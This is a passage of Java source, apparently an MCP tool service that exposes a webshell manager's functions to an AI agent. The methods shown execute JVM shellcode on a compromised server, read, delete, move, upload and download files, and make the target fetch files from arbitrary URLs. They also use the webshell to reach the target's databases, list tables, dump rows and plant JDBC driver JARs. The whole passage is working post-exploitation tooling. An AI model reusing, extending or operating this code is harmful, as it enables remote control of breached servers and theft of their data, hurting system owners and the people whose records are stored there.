                java.lang.reflect.Method m = pl.getClass().getMethod("jvmShellcode", String.class, boolean.class, boolean.class);
                result = (String) m.invoke(pl, sc, Boolean.valueOf(debug), Boolean.valueOf(capture));
            }
            if (result == null || result.isEmpty()) return "(\u65e0\u8f93\u51fa)";
            return result;
        } catch (java.lang.reflect.InvocationTargetException ite) {
            Throwable c = ite.getCause() != null ? ite.getCause() : ite;
            return "\u6267\u884c\u5931\u8d25: " + briefTrace(c);
        } catch (Exception e) {
            return "\u6267\u884c\u5931\u8d25: " + e;
        }
    }

    // --- File Operations ---
    private String fileList(Map<String, Object> a) {
        ShellEntity sh = getShellInit(a);
        Payload pl = sh.getPayloadModule();
        String path = (String) a.get("path");
        if (path == null || path.isEmpty()) path = pl.currentDir();
        try {
            core.shell.GFile[] files = pl.getFile(path);
            if (files == null || files.length == 0) return "\u76ee\u5f55\u4e3a\u7a7a: " + path;
            StringBuilder sb = new StringBuilder("\u76ee\u5f55: " + path + "\n");
            for (core.shell.GFile f : files) {
                sb.append(f.isDirectory() ? "D " : "F ");
                sb.append(String.format("%-12s", f.isDirectory() ? "" : String.valueOf(f.length())));
                sb.append("  ").append(f.lastModifiedStr());
                sb.append("  ").append(f.getName()).append("\n");
            }
            return sb.toString();
        } catch (Exception e) {
            return "\u5217\u76ee\u5f55\u5931\u8d25: " + e.getMessage();
        }
    }

    private String fileRead(Map<String, Object> a) {
        ShellEntity sh = getShellInit(a);
        Payload pl = sh.getPayloadModule();
        String path = (String) a.get("path");
        // Check file size first to avoid loading huge files into AI context
        long size = pl.getFileSize(path);
        if (size > 512 * 1024) {
            return "\u6587\u4ef6\u8fc7\u5927(" + size + " bytes)\uff0c\u8bf7\u7528 file_download_local \u4e0b\u8f7d\u5230\u672c\u5730\u518d\u67e5\u770b";
        }
        byte[] data = pl.downloadFile(path);
        if (data == null || data.length == 0) return "\u6587\u4ef6\u4e3a\u7a7a\u6216\u4e0d\u5b58\u5728";
        // \u4f18\u5148\u7528\u53c2\u6570 encoding\uff0c\u5176\u6b21 Shell \u914d\u7f6e\u7f16\u7801\uff08\u907f\u514d\u5199\u6b7b UTF-8 \u5bfc\u81f4\u4e2d\u6587\u4e71\u7801\uff09
        String enc = a.containsKey("encoding") ? String.valueOf(a.get("encoding")) : safeEncoding(sh.getEncoding());
        if (enc == null || enc.isEmpty() || "null".equalsIgnoreCase(enc)) enc = safeEncoding(sh.getEncoding());
        try { return new String(data, enc); }
        catch (Exception e) {
            try { return new String(data, StandardCharsets.UTF_8); }
            catch (Exception e2) { return "[Binary] \u8bf7\u7528 file_download_local \u4e0b\u8f7d"; }
        }
    }

    private String fileDelete(Map<String, Object> a) {
        ShellEntity sh = getShellInit(a);
        Payload pl = sh.getPayloadModule();
        boolean ok = pl.deleteFile((String) a.get("path"));
        
        return ok ? "\u5220\u9664\u6210\u529f" : "\u5220\u9664\u5931\u8d25";
    }

    private String fileCopy(Map<String, Object> a) {
        ShellEntity sh = getShellInit(a);
        Payload pl = sh.getPayloadModule();
        boolean ok = pl.copyFile((String) a.get("src"), (String) a.get("dest"));
        
        return ok ? "\u590d\u5236\u6210\u529f" : "\u590d\u5236\u5931\u8d25";
    }

    private String fileMove(Map<String, Object> a) {
        ShellEntity sh = getShellInit(a);
        Payload pl = sh.getPayloadModule();
        boolean ok = pl.moveFile((String) a.get("src"), (String) a.get("dest"));
        
        return ok ? "\u79fb\u52a8\u6210\u529f" : "\u79fb\u52a8\u5931\u8d25";
    }

    private String fileMkdir(Map<String, Object> a) {
        ShellEntity sh = getShellInit(a);
        Payload pl = sh.getPayloadModule();
        boolean ok = pl.newDir((String) a.get("path"));
        
        return ok ? "\u521b\u5efa\u6210\u529f" : "\u521b\u5efa\u5931\u8d25";
    }

    private String fileAttr(Map<String, Object> a) {
        ShellEntity sh = getShellInit(a);
        Payload pl = sh.getPayloadModule();
        boolean ok = pl.setFileAttr((String) a.get("path"), (String) a.get("type"), (String) a.get("attr"));
        
        return ok ? "\u8bbe\u7f6e\u6210\u529f" : "\u8bbe\u7f6e\u5931\u8d25";
    }

    private String fileRemoteDown(Map<String, Object> a) {
        ShellEntity sh = getShellInit(a);
        Payload pl = sh.getPayloadModule();
        boolean ok = pl.fileRemoteDown((String) a.get("url"), (String) a.get("savePath"));
        
        return ok ? "\u4e0b\u8f7d\u6210\u529f" : "\u4e0b\u8f7d\u5931\u8d25";
    }

    private String fileRoots(Map<String, Object> a) {
        ShellEntity sh = getShellInit(a);
        Payload pl = sh.getPayloadModule();
        String[] roots = pl.listFileRoot();
        
        StringBuilder sb = new StringBuilder();
        for (String r : roots) sb.append(r).append("\n");
        return sb.toString();
    }

    // --- Upload local file directly (server reads, auto-chunks) ---
    private String fileUploadLocal(Map<String, Object> a) throws InterruptedException {
        String localPath = (String) a.get("localPath");
        String remotePath = (String) a.get("remotePath");
        if (localPath == null || remotePath == null) throw McpToolException.invalidParam("\u7f3a\u5c11 localPath \u6216 remotePath");
        java.nio.file.Path safeLocal = securityFilter.validateLocalFilePath(localPath, false);
        java.io.File f = safeLocal.toFile();
        if (!f.exists()) throw McpToolException.notFound("\u672c\u5730\u6587\u4ef6\u4e0d\u5b58\u5728: " + safeLocal);
        try {
            ShellEntity sh = getShellInit(a);
            Payload pl = sh.getPayloadModule();
            byte[] data = java.nio.file.Files.readAllBytes(safeLocal);
            long size = f.length();
            if (size > 1048576) {
                int chunkSize = sh.getOnceBigFileUploadByteNum();
                if (chunkSize <= 0) chunkSize = 1048576;
                long pos = 0;
                while (pos < size) {
                    McpTaskManager.checkCancelledNow();
                    int len = (int) Math.min(chunkSize, size - pos);
                    byte[] chunk = new byte[len];
                    System.arraycopy(data, (int) pos, chunk, 0, len);
                    pl.bigFileUpload(remotePath, pos, chunk);
                    pos += len;
                    McpTaskManager.emitProgress((double) pos, (double) size, "uploaded " + pos + "/" + size + " bytes");
                }
                return "\u4e0a\u4f20\u6210\u529f! " + size + " bytes -> " + remotePath;
            } else {
                boolean ok = pl.uploadFile(remotePath, data);
                if (!ok) throw McpToolException.ioError("\u4e0a\u4f20\u5931\u8d25", null);
                return "\u4e0a\u4f20\u6210\u529f! " + size + " bytes -> " + remotePath;
            }
        } catch (InterruptedException ie) { throw ie; }
        catch (McpToolException mte) { throw mte; }
        catch (Exception ex) { throw McpToolException.ioError("\u4e0a\u4f20\u5931\u8d25: " + ex.getMessage(), ex); }
    }

    // --- Download remote file directly to local (server writes) ---
    // 超过 onceBigFileDownloadByteNum（默认 1MB）时走 bigFileDownload 分块写入，
    // 避免整文件一个响应听在内存里（数百 MB 会撞超时/内存）。
    private String fileDownloadLocal(Map<String, Object> a) {
        String remotePath = (String) a.get("remotePath");
        String localPath = (String) a.get("localPath");
        if (remotePath == null || localPath == null) throw McpToolException.invalidParam("\u7f3a\u5c11 remotePath \u6216 localPath");
        java.nio.file.Path safeLocal = securityFilter.validateLocalFilePath(localPath, true);
        try {
            ShellEntity sh = getShellInit(a);
            Payload pl = sh.getPayloadModule();
            java.nio.file.Path parent = safeLocal.getParent();
            if (parent != null && !java.nio.file.Files.exists(parent)) java.nio.file.Files.createDirectories(parent);

            long size = -1L;
            try { size = pl.getFileSize(remotePath); } catch (Exception ignored) { }
            int chunk = sh.getOnceBigFileDownloadByteNum();
            if (chunk <= 0) chunk = 1048576;

            if (size > chunk) {
                int threads = sh.getBigFileDownloadThreadNum();
                if (threads <= 0) threads = 5;
                if (threads > 16) threads = 16;
                final long total = size;
                final int chunkSize = chunk;
                final long chunkCount = (total + chunkSize - 1) / chunkSize;
                final java.util.concurrent.atomic.AtomicLong cursor = new java.util.concurrent.atomic.AtomicLong(0);
                final java.util.concurrent.atomic.AtomicLong done = new java.util.concurrent.atomic.AtomicLong(0);
                final java.util.concurrent.atomic.AtomicReference<Exception> err =
                        new java.util.concurrent.atomic.AtomicReference<Exception>();
                final McpTaskManager.ExecutionContext taskCtx = McpTaskManager.currentContext();
                final java.io.RandomAccessFile raf = new java.io.RandomAccessFile(safeLocal.toFile(), "rw");
                raf.setLength(total);
                final java.nio.channels.FileChannel fc = raf.getChannel();
                java.util.List<Thread> workers = new java.util.ArrayList<Thread>();
                for (int i = 0; i < threads; i++) {
                    Thread worker = new Thread(new Runnable() {
                        public void run() {
                            while (err.get() == null) {
                                if (taskCtx != null && taskCtx.isCancelled()) {
                                    err.compareAndSet(null, new java.io.IOException("下载已取消"));
                                    return;
                                }
                                long idx = cursor.getAndIncrement();
                                if (idx >= chunkCount) {
                                    return;
                                }
                                long off = idx * chunkSize;
                                int want = (int) Math.min((long) chunkSize, total - off);
                                int attempts = 0;
                                while (true) {
                                    byte[] part = null;
                                    try {
                                        part = pl.bigFileDownload(remotePath, off, want);
                                    } catch (Exception e) {
                                        part = null;
                                    }
                                    if (part != null && part.length > 0) {
                                        try {
                                            synchronized (fc) {
                                                fc.position(off);
                                                fc.write(java.nio.ByteBuffer.wrap(part));
                                            }
                                        } catch (Exception we) {
                                            err.compareAndSet(null, we);
                                            return;
                                        }
                                        long d = done.addAndGet(part.length);
                                        if (taskCtx != null) {
                                            taskCtx.reportProgress((double) d, (double) total,
                                                    "downloaded " + d + "/" + total + " bytes");
                                        }
                                        break;
                                    }
                                    if (++attempts > 3) {
                                        err.compareAndSet(null, new java.io.IOException(
                                                "\u5206\u5757\u4e0b\u8f7d\u5931\u8d25 offset=" + off + "/" + total));
                                        return;
                                    }
                                    try { Thread.sleep(300L * attempts); } catch (InterruptedException ie) {
                                        Thread.currentThread().interrupt();
                                        return;
                                    }
                                }
                            }
                        }
                    }, "mcp-download-" + i);
                    workers.add(worker);
                    worker.start();
                }
                for (Thread worker : workers) {
                    try { worker.join(); } catch (InterruptedException ie) {
                        Thread.currentThread().interrupt();
                        throw new java.io.IOException("\u4e0b\u8f7d\u88ab\u4e2d\u65ad");
                    }
                }
                try { fc.close(); } catch (Exception ignored) { }
                try { raf.close(); } catch (Exception ignored) { }
                Exception failure = err.get();
                if (failure != null) {
                    throw failure;
                }
                if (done.get() != total) {
                    throw new java.io.IOException("\u4e0b\u8f7d\u4e0d\u5b8c\u6574: " + done.get() + "/" + total);
                }
                return "\u4e0b\u8f7d\u6210\u529f! " + total + " bytes -> " + safeLocal
                        + " (chunked " + chunkSize + "B x " + threads + " threads)";
            }

            byte[] data = pl.downloadFile(remotePath);
            if (data == null || data.length == 0) throw McpToolException.notFound("\u4e0b\u8f7d\u5931\u8d25: \u8fdc\u7a0b\u6587\u4ef6\u4e3a\u7a7a\u6216\u4e0d\u5b58\u5728");
            java.nio.file.Files.write(safeLocal, data);
            return "\u4e0b\u8f7d\u6210\u529f! " + data.length + " bytes -> " + safeLocal;
        } catch (McpToolException mte) { throw mte; }
        catch (Exception ex) { throw McpToolException.ioError("\u4e0b\u8f7d\u5931\u8d25: " + ex.getMessage(), ex); }
    }


    // --- Database: Shell \u5df2\u4fdd\u5b58\u8fde\u63a5 + \u539f\u7248 ShellDatabasePanel.execSql ---
    /**
     * DB failures bubble up from the payload layer, which reports a blank
     * message when the target replies with something that is not a payload
     * (read timeout, error page, JDBC driver missing). That used to surface as a
     * bare "连接失败: " with nothing after it.
     */
    private static String dbFailMsg(String prefix, Exception ex) {
        String m = ex == null ? null : ex.getMessage();
        if (m == null || m.trim().isEmpty()) {
            m = "目标端未返回可解析结果 (execSql 未正常执行; 常见原因: 目标端缺少 JDBC 驱动 / 读取超时 / 数据库不可达)";
        }
        return prefix + m.trim();
    }

    private String dbConnect(Map<String, Object> a) {
        try {
            ShellEntity sh = getShellInit(a);
            mergeDbConnectArgs(a);
            DbInfo dbInfo = resolveDbInfo(sh, a);
            if (dbInfo == null) {
                return "\u7f3a\u5c11\u8fde\u63a5\u53c2\u6570\u3002\u4f8b: target=127.0.0.1 1433 sa 123456 sqlserver\n" + dbNeedConfigHint(sh);
            }
            if (isBlank(dbInfo.getHost()) || isBlank(dbInfo.getDatabaseType())) {
                return "\u7f3a\u5c11 host \u6216\u5e93\u7c7b\u578b\u3002\u4f8b: 127.0.0.1 1433 sa 123456 sqlserver";
            }
            ensureDbDefaults(dbInfo);
            ensureDbDrive(sh, dbInfo);
            persistDbInfo(sh, dbInfo);
            rememberDbConfig(sh, dbInfo);
            String type = dbInfo.getDatabaseType();
            String tpl = dbTemplate(type, "getAllDatabase");
            if (tpl == null) {
                return "\u5df2\u5199\u5165\u8fde\u63a5 " + nvl(dbInfo.getConfigName()) + " \u4f46\u65e0\u5217\u5e93\u6a21\u677f: " + type;
            }
            Object result = execDb(sh, dbInfo, "select", tpl);
            return "\u5df2\u7ecf WebShell \u8fde\u5e93: " + nvl(dbInfo.getConfigName())
                    + "\t" + type + "\t" + nvl(dbInfo.getHost()) + ":" + dbInfo.getPort()
                    + "\tuser=" + nvl(dbInfo.getUsername())
                    + "\tdb=" + nvl(dbInfo.getCurrentDatabase())
                    + "\n" + formatDbResult(result);
        } catch (Exception ex) {
            return dbFailMsg("\u8fde\u63a5\u5931\u8d25: ", ex);
        }
    }

    private String dbExec(Map<String, Object> a) {
        String sql = strArg(a.get("sql"));
        if (isBlank(sql)) return "\u7f3a\u5c11 sql";
        try {
            ShellEntity sh = getShellInit(a);
            DbInfo dbInfo = resolveDbInfo(sh, a);
            if (dbInfo == null) return dbNeedConfigHint(sh);
            rememberDbConfig(sh, dbInfo);
            String execType = inferExecType(sql, strArg(a.get("execType")));
            return formatDbResult(execDb(sh, dbInfo, execType, sql));
        } catch (Exception ex) {
            return dbFailMsg("SQL \u5931\u8d25: ", ex);
        }
    }

    private String dbDatabases(Map<String, Object> a) {
        return dbRunTemplate(a, "getAllDatabase", null, null);
    }

    private String dbTables(Map<String, Object> a) {
        String database = firstNonBlank(strArg(a.get("database")), strArg(a.get("dbName")));
        if (isBlank(database)) return "\u7f3a\u5c11 database(\u5e93\u540d)";
        if (isBlank(a.get("dbName"))) a.put("dbName", database);
        return dbRunTemplate(a, "getTableByDatabase", database, null);
    }

    private String dbPreview(Map<String, Object> a) {
        String table = strArg(a.get("table"));
        if (isBlank(table)) return "\u7f3a\u5c11 table";
        String database = firstNonBlank(strArg(a.get("database")), strArg(a.get("dbName")));
        if (!isBlank(database) && isBlank(a.get("dbName"))) a.put("dbName", database);
        return dbRunTemplate(a, "getTableDataByDT", database, table);
    }

    private String dbCount(Map<String, Object> a) {
        String table = strArg(a.get("table"));
        if (isBlank(table)) return "\u7f3a\u5c11 table";
        String database = firstNonBlank(strArg(a.get("database")), strArg(a.get("dbName")));
        if (!isBlank(database) && isBlank(a.get("dbName"))) a.put("dbName", database);
        return dbRunTemplate(a, "getCountByDT", database, table);
    }

    private String dbRunTemplate(Map<String, Object> a, String suffix, String database, String table) {
        try {
            ShellEntity sh = getShellInit(a);
            DbInfo dbInfo = resolveDbInfo(sh, a);
            if (dbInfo == null) return dbNeedConfigHint(sh);
            if (!isBlank(database)) {
                dbInfo.setCurrentDatabase(database);
            }
            String type = dbInfo.getDatabaseType();
            if (isBlank(type)) return "\u7f3a\u5c11 dbType";
            String tpl = dbTemplate(type, suffix);
            if (tpl == null) return "\u4e0d\u652f\u6301\u7684\u6a21\u677f: " + type + "-" + suffix;
            String dbName = firstNonBlank(database, dbInfo.getCurrentDatabase(), "");
            String sql = tpl.replace("{databaseName}", dbName).replace("{tableName}", table == null ? "" : table);
            rememberDbConfig(sh, dbInfo);
            return formatDbResult(execDb(sh, dbInfo, "select", sql));
        } catch (Exception ex) {
            return dbFailMsg("\u67e5\u8be2\u5931\u8d25: ", ex);
        }
    }

    private String dbListTypes(Map<String, Object> a) {
        ShellEntity sh = getShellInit(a);
        String[] types = sh.getPayloadModule().getSupportDatabaseTypes();
        return types == null || types.length == 0 ? "\u65e0\u652f\u6301\u7684\u6570\u636e\u5e93\u7c7b\u578b" : String.join(", ", types);
    }

    @SuppressWarnings("unchecked")
    private String dbConfigs(Map<String, Object> a) {
        ShellEntity sh = getShell(a);
        String action = String.valueOf(a.getOrDefault("action", "list"));
        switch (action) {
            case "list": {
                String[] configs = sh.listDatabaseConfigs();
                if (configs == null || configs.length == 0) return "\u65e0\u6570\u636e\u5e93\u914d\u7f6e";
                StringBuilder sb = new StringBuilder();
                for (String name : configs) {
                    DbInfo info = sh.getDbInfo(name);
                    sb.append(name);
                    if (info != null) {
                        sb.append("\t").append(nvl(info.getDatabaseType()))
                                .append("\t").append(nvl(info.getHost())).append(":").append(info.getPort())
                                .append("\t").append(nvl(info.getCurrentDatabase()))
                                .append("\t").append(nvl(info.getUsername()));
                    }
                    sb.append("\n");
                }
                return sb.toString();
            }
            case "get": {
                DbInfo info = sh.getDbInfo(strArg(a.get("configName")));
                return info != null ? formatDbInfo(info) : "\u672a\u627e\u5230";
            }
            case "add":
            case "update": {
                DbInfo info = dbInfoFromArgs(a);
                if (info == null) return "\u7f3a\u5c11\u914d\u7f6e: \u4f20 dbInfo YAML \u6216 configName+dbType+dbHost \u7b49\u5e73\u94fa\u5b57\u6bb5";
                if (isBlank(info.getConfigName())) return "\u7f3a\u5c11 configName";
                boolean ok = "add".equals(action) ? sh.addDbIfo(info) : sh.updateDbIfo(info);
                return ok ? "\u6210\u529f: " + info.getConfigName() : ("add".equals(action) ? "\u5931\u8d25(\u53ef\u80fd\u5df2\u5b58\u5728)" : "\u5931\u8d25");
            }
            case "delete":
                return sh.deleteDbInfo(strArg(a.get("configName"))) ? "\u5220\u9664\u6210\u529f" : "\u5220\u9664\u5931\u8d25";
            default:
                return "\u672a\u77e5\u64cd\u4f5c: " + action + " (\u652f\u6301 list/add/get/update/delete)";
        }
    }

    /** Prefer GUI-saved DatabaseConfig_*; same store as the Database tab. */
    private DbInfo resolveSavedDbInfo(ShellEntity sh, String configName) {
        if (!isBlank(configName)) {
            DbInfo named = sh.getDbInfo(configName);
            if (named == null) {
                throw new RuntimeException("\u672a\u627e\u5230\u6570\u636e\u5e93\u8fde\u63a5: " + configName + "\uff0c\u7528 db_configs action=list \u67e5");
            }
            return named;
        }
        String last = dbActiveConfig.get(sh.getId());
        if (!isBlank(last)) {
            DbInfo remembered = sh.getDbInfo(last);
            if (remembered != null) {
                return remembered;
            }
        }
        String[] configs = sh.listDatabaseConfigs();
        if (configs != null && configs.length > 0) {
            return sh.getDbInfo(configs[0]);
        }
        return null;
    }

    private DbInfo resolveDbInfo(ShellEntity sh, Map<String, Object> a) {
        mergeDbConnectArgs(a);
        boolean hasInline = !isBlank(a.get("dbHost")) || !isBlank(a.get("dbType"))
                || !isBlank(a.get("dbUser")) || !isBlank(a.get("target"));
        DbInfo dbInfo = null;
        if (!isBlank(a.get("configName")) || !hasInline) {
            try {
                dbInfo = resolveSavedDbInfo(sh, strArg(a.get("configName")));
            } catch (RuntimeException ex) {
                if (!hasInline) {
                    throw ex;
                }
            }
        }
        if (dbInfo == null) {
            if (!hasInline) {
                return null;
            }
            dbInfo = new DbInfo();
        }
        applyDbArgs(dbInfo, a);
        ensureDbDefaults(dbInfo);
        return dbInfo;
    }

    /** Accept "127.0.0.1 1433 sa 123456 sqlserver" plus host/port/user/pass aliases. */
    private void mergeDbConnectArgs(Map<String, Object> a) {
        aliasIfAbsent(a, "host", "dbHost");
        aliasIfAbsent(a, "ip", "dbHost");
        aliasIfAbsent(a, "port", "dbPort");
        aliasIfAbsent(a, "user", "dbUser");
        aliasIfAbsent(a, "username", "dbUser");
        aliasIfAbsent(a, "password", "dbPass");
        aliasIfAbsent(a, "pass", "dbPass");
        aliasIfAbsent(a, "type", "dbType");
        aliasIfAbsent(a, "database", "dbName");
        String target = firstNonBlank(strArg(a.get("target")), strArg(a.get("connect")));
        if (isBlank(target)) {
            return;
        }
        Map<String, Object> parsed = parseDbTarget(target);
        for (Map.Entry<String, Object> e : parsed.entrySet()) {
            if (isBlank(a.get(e.getKey()))) {
                a.put(e.getKey(), e.getValue());
            }
        }
    }

    private static void aliasIfAbsent(Map<String, Object> a, String from, String to) {
        if (isBlank(a.get(to)) && !isBlank(a.get(from))) {
            a.put(to, a.get(from));
        }
    }

    private Map<String, Object> parseDbTarget(String target) {
        Map<String, Object> m = new java.util.LinkedHashMap<>();
        if (isBlank(target)) {
            return m;
        }
        java.util.ArrayList<String> tokens = new java.util.ArrayList<>();
        for (String raw : target.trim().replace(',', ' ').split("\\s+")) {
            if (raw.isEmpty()) {
                continue;
            }
            int colon = raw.lastIndexOf(':');
            if (colon > 0 && colon < raw.length() - 1 && raw.substring(colon + 1).matches("\\d{1,5}")) {
                tokens.add(raw.substring(0, colon));
                tokens.add(raw.substring(colon + 1));
            } else {
                tokens.add(raw);
            }
        }
        java.util.ArrayList<String> leftover = new java.util.ArrayList<>();
        for (String tok : tokens) {
            String type = normalizeDbType(tok);
            if (type != null && isBlank(m.get("dbType"))) {
                m.put("dbType", type);
            } else if (tok.matches("\\d{1,5}") && isBlank(m.get("dbPort"))) {
                int p = toInt(tok, 0);
                if (p > 0 && p <= 65535) {
                    m.put("dbPort", tok);
                } else {
                    leftover.add(tok);
                }
            } else if (isDbHostToken(tok) && isBlank(m.get("dbHost"))) {
                m.put("dbHost", tok);
            } else {
                leftover.add(tok);
            }
        }
        if (isBlank(m.get("dbHost")) && !leftover.isEmpty()) {
            m.put("dbHost", leftover.remove(0));
        }
        if (!leftover.isEmpty() && isBlank(m.get("dbUser"))) {
            m.put("dbUser", leftover.remove(0));
        }
        if (!leftover.isEmpty() && isBlank(m.get("dbPass"))) {
            m.put("dbPass", leftover.remove(0));
        }
        if (!leftover.isEmpty() && isBlank(m.get("dbName"))) {
            m.put("dbName", leftover.remove(0));
        }
        return m;
    }

    private static String normalizeDbType(String tok) {
        if (tok == null) {
            return null;
        }
        String t = tok.toLowerCase();
        if ("mssql".equals(t) || "mssqlserver".equals(t) || "sqlserver".equals(t)) {
            return "sqlserver";
        }
        if ("postgres".equals(t) || "pgsql".equals(t) || "postgresql".equals(t)) {
            return "postgresql";
        }
        if ("mysql".equals(t) || "oracle".equals(t) || "sqlite".equals(t)) {
            return t;
        }
        return null;
    }

    private static boolean isDbHostToken(String tok) {
        if (tok == null || tok.isEmpty()) {
            return false;
        }
        String t = tok.toLowerCase();
        if ("localhost".equals(t) || "127.0.0.1".equals(t) || "::1".equals(t)) {
            return true;
        }
        if (t.matches("\\d{1,3}(\\.\\d{1,3}){3}")) {
            return true;
        }
        return t.indexOf('.') > 0 && t.matches("[A-Za-z0-9._\\-]+");
    }

    private void ensureDbDefaults(DbInfo dbInfo) {
        if (dbInfo == null) {
            return;
        }
        if (isBlank(dbInfo.getDatabaseType()) && dbInfo.getPort() > 0) {
            switch (dbInfo.getPort()) {
                case 1433: dbInfo.setDatabaseType("sqlserver"); break;
                case 3306: dbInfo.setDatabaseType("mysql"); break;
                case 1521: dbInfo.setDatabaseType("oracle"); break;
                case 5432: dbInfo.setDatabaseType("postgresql"); break;
                case 5236: dbInfo.setDatabaseType("dm"); break;
                case 54321: dbInfo.setDatabaseType("kingbase"); break;
                default: break;
            }
        }
        if (dbInfo.getPort() <= 0) {
            dbInfo.setPort(defaultDbPort(dbInfo.getDatabaseType()));
        }
        if (isBlank(dbInfo.getCurrentDatabase())) {
            String type = nvl(dbInfo.getDatabaseType()).toLowerCase();
            if ("sqlserver".equals(type)) {
                dbInfo.setCurrentDatabase("master");
            } else if ("mysql".equals(type)) {
                dbInfo.setCurrentDatabase("mysql");
            } else if ("postgresql".equals(type)) {
                dbInfo.setCurrentDatabase("postgres");
            }
        }
        if (isBlank(dbInfo.getConfigName())) {
            String auto = nvl(dbInfo.getDatabaseType()) + "-" + nvl(dbInfo.getHost()) + "-" + dbInfo.getPort();
            dbInfo.setConfigName(auto.replaceAll("[^A-Za-z0-9._-]", "_"));
        }
        String cs = null;
        try {
            cs = dbInfo.getDatabaseCharset();
        } catch (Throwable ignored) {
        }
        if (isBlank(cs)) {
            dbInfo.setDatabaseCharset("UTF-8");
        }
    }

    private void persistDbInfo(ShellEntity sh, DbInfo dbInfo) {
        if (sh == null || dbInfo == null || isBlank(dbInfo.getConfigName())) {
            return;
        }
        if (!sh.addDbIfo(dbInfo)) {
            sh.updateDbIfo(dbInfo);
        }
    }

    private void rememberDbConfig(ShellEntity sh, DbInfo dbInfo) {
        if (sh != null && dbInfo != null && !isBlank(dbInfo.getConfigName())) {
            dbActiveConfig.put(sh.getId(), dbInfo.getConfigName());
        }
    }

    /**
     * Same path as the Database tab: live ShellDatabasePanel.execSql when the
     * shell window is open; otherwise Payload.execSql with the saved DbInfo.
     */
    private void ensureDbDrive(ShellEntity sh, DbInfo dbInfo) {
        if (dbInfo == null || !isBlank(dbInfo.getDatabaseDrive())) {
            return;
        }
        String type = dbInfo.getDatabaseType();
        if (isBlank(type) || sh == null || sh.getPayloadModule() == null) {
            return;
        }
        try {
            String[] drives = sh.getPayloadModule().getDatabaseDrives(type);
            if (drives != null && drives.length > 0 && !isBlank(drives[0])) {
                dbInfo.setDatabaseDrive(drives[0]);
            }
        } catch (Throwable ignored) {
        }
    }

    /**
     * SQL templates for DB types added after the jar-only core.ui.config.DatabaseSql
     * class was compiled (DM8 / KingbaseES V8). Same {databaseName}/{tableName}
     * placeholders and &lt;type&gt;-&lt;suffix&gt; keys as that map.
     */
    private static final java.util.Map<String, String> EXTRA_DB_SQL = new java.util.HashMap<String, String>();
    static {
        // 达梦 DM8：Oracle 兼容视图（DBeaver 的达梦插件同样用 ALL_TABLES ... WHERE owner=）
        EXTRA_DB_SQL.put("dm-getAllDatabase", "SELECT USERNAME FROM ALL_USERS ORDER BY 1");
        EXTRA_DB_SQL.put("dm-getTableByDatabase", "SELECT TABLE_NAME FROM ALL_TABLES WHERE OWNER='{databaseName}'");
        EXTRA_DB_SQL.put("dm-getTableDataByDT", "SELECT * FROM \"{databaseName}\".\"{tableName}\" WHERE ROWNUM<=10");
        EXTRA_DB_SQL.put("dm-getCountByDT", "SELECT COUNT(1) FROM \"{databaseName}\".\"{tableName}\"");
        // 人大金仓 KingbaseES V8：PostgreSQL 兼容，模板与 postgresql 同形
        EXTRA_DB_SQL.put("kingbase-getAllDatabase", "SELECT datname FROM pg_database where datistemplate='f'");
        EXTRA_DB_SQL.put("kingbase-getTableByDatabase", "SELECT table_name FROM information_schema.tables WHERE table_type='BASE TABLE' AND table_schema NOT IN ('pg_catalog', 'information_schema')");
        EXTRA_DB_SQL.put("kingbase-getTableDataByDT", "SELECT * FROM \"{tableName}\" limit 10");
        EXTRA_DB_SQL.put("kingbase-getCountByDT", "SELECT COUNT(1) FROM \"{tableName}\"");
    }

    /** DatabaseSql first, then the built-in extras. */
    private static String dbTemplate(String type, String suffix) {
        if (type == null) return null;
        String key = type.toLowerCase() + "-" + suffix;
        String tpl = DatabaseSql.sqlMap.get(key);
        return tpl != null ? tpl : EXTRA_DB_SQL.get(key);
    }

    /** Bundled JDBC driver asset name for a DB type (see JarLoader.DB_JARS). */
    private static String bundledDbJarName(String dbType) {
        if (dbType == null) return null;
        String t = dbType.trim().toLowerCase();
        if (t.contains("mysql") || t.contains("maria")) return "mysql";
        if (t.contains("oracle")) return "ojdbc5";
        if (t.contains("sqlserver") || t.contains("mssql")) return "sqljdbc41";
        if (t.contains("dm") || t.contains("dameng")) return "dm";
        if (t.contains("kingbase") || t.contains("kes")) return "kingbase";
        return null;
    }

    /** shellId|dbType whose driver availability on the target is already settled. */
    private static final java.util.Set<String> dbDriverReady =
            java.util.Collections.synchronizedSet(new java.util.HashSet<String>());
    /** shellId|dbType whose bundled driver jar has already been shipped. */
    private static final java.util.Set<String> dbDriverShipped =
            java.util.Collections.synchronizedSet(new java.util.HashSet<String>());

    /**
     * Make sure the target can load a JDBC driver for this DB type: ask the
     * JarLoader plugin whether the driver class exists on the target's
     * classpath, and ship the bundled assets/&lt;name&gt;.jar only when it does
     * not. The GUI DatabaseManage panel has a manual "LoadDbJar" button for the
     * same job; the MCP path had no equivalent and just failed on a target
     * without the driver (WEB-INF/lib etc.).
     *
     * Never throws: if the check itself fails the caller falls back to a plain
     * execute and reports whatever the payload says.
     */
    private boolean ensureDbDriver(ShellEntity sh, DbInfo dbInfo) {
        if (sh == null || dbInfo == null) return false;
        String key = sh.getId() + "|" + dbInfo.getDatabaseType();
        if (dbDriverReady.contains(key)) return true;
        String driver = dbInfo.getDatabaseDrive();
        try {
            Class<?> jl = Class.forName("shells.plugins.java.JarLoader");
            Object plugin = jl.newInstance();
            jl.getMethod("init", ShellEntity.class).invoke(plugin, sh);
            if (driver != null && !driver.trim().isEmpty()) {
                Object has = jl.getMethod("hasClass", String.class).invoke(plugin, driver.trim());
                if (Boolean.TRUE.equals(has)) {
                    Log.log("[MCP] JDBC driver already on target classpath: " + driver);
                    dbDriverReady.add(key);
                    return true;
                }
                Log.log("[MCP] JDBC driver missing on target: " + driver);
            }
            return shipBundledDbDriver(sh, dbInfo, plugin, jl);
        } catch (Throwable t) {
            Log.log("[MCP] JDBC driver check failed: " + t);
            return false;
        }
    }

    /** Ship shells/plugins/java/assets/&lt;jdbc&gt;.jar to the target once per shell+type. */
    private boolean shipBundledDbDriver(ShellEntity sh, DbInfo dbInfo, Object plugin, Class<?> jl) {
        String name = bundledDbJarName(dbInfo.getDatabaseType());
        if (name == null) return false;
        String key = sh.getId() + "|" + dbInfo.getDatabaseType();
        if (dbDriverShipped.contains(key)) return true;
        try {
            java.io.InputStream in = McpService.class.getResourceAsStream("/shells/plugins/java/assets/" + name + ".jar");
            if (in == null) {
                Log.log("[MCP] bundled driver asset missing: " + name + ".jar");
                return false;
            }
            byte[] jar = util.functions.readInputStreamAutoClose(in);
            Object ok = jl.getMethod("loadJar", byte[].class).invoke(plugin, new Object[]{jar});
            Log.log("[MCP] shipped bundled JDBC driver " + name + ".jar (" + jar.length + " bytes) -> " + ok);
